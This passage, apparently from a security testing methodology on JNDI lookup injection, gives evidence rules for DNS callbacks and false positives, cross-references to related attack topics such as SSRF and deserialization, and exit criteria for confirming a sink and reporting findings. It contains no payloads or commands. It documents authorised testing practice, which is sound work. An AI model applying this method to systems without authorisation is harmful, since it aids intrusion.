| `given-009` | A DNS hit is a readable channel even when HTTP output is absent, and one hit does not name the command that produced it; use a unique label and correlate. Basis of the J3 and J8 attribution rules. |
| `synack-062` | An echoed payload is not execution, one hit is not a channel, and a scanner verdict only means its read-back failed. Basis of the false-positive table. |
| `synack-013` | Framework-RCE reporting is a version-check trigger, not applicability, and a patched original bug does not clear a variant. Basis of the version matrix discipline and the "test the sink" rule. |
| `vendor-026` | A negative needs a falsifiable statement of what would change the verdict. Basis of the E2 negative row and the reopen condition in the decision tree. |

## See Also

- `log-injection`: the log line, its parsers and its readers; T10 there is the
  lookup test this file deepens.
- `ssrf`: egress, internal addressing and protocol translation when the callback
  question becomes a reachability question.
- `insecure-deserialization`: the gadget chain once a lookup returns an object.
- `expression-language-injection`: the expression sink, which is a different
  parser even when the delimiters look the same.
- `oast-out-of-band`, `blind-evidence-and-exfil`: collaborator and exfil channel
  mechanics.
- `class-evidence-gate`, `finding-report-writing`: grades and report shape.
- `chain-building`: when the sink is one hop in a longer chain.

## Exit criteria and summary

- The sink is named: logger message path, custom lookup, config refresh or error
  formatter, plus the field that reaches it.
- One payload and one control are captured through the platform, and the callback
  with its token, source address and protocol is quoted.
- The logger and version are identified from a response artifact, not inferred
  from a header alone.
- The trust-flag ceiling is stated: callback, object, class fetch or gadget.
- The negative cases record the control that failed and the reopen condition.
- The token TTL is short; account and collector are cleaned up.

JNDI is a parser that resolves names, so any field that becomes a name is a
candidate. Prove the name resolved, keep the callback clean, and never describe
code execution you did not see.
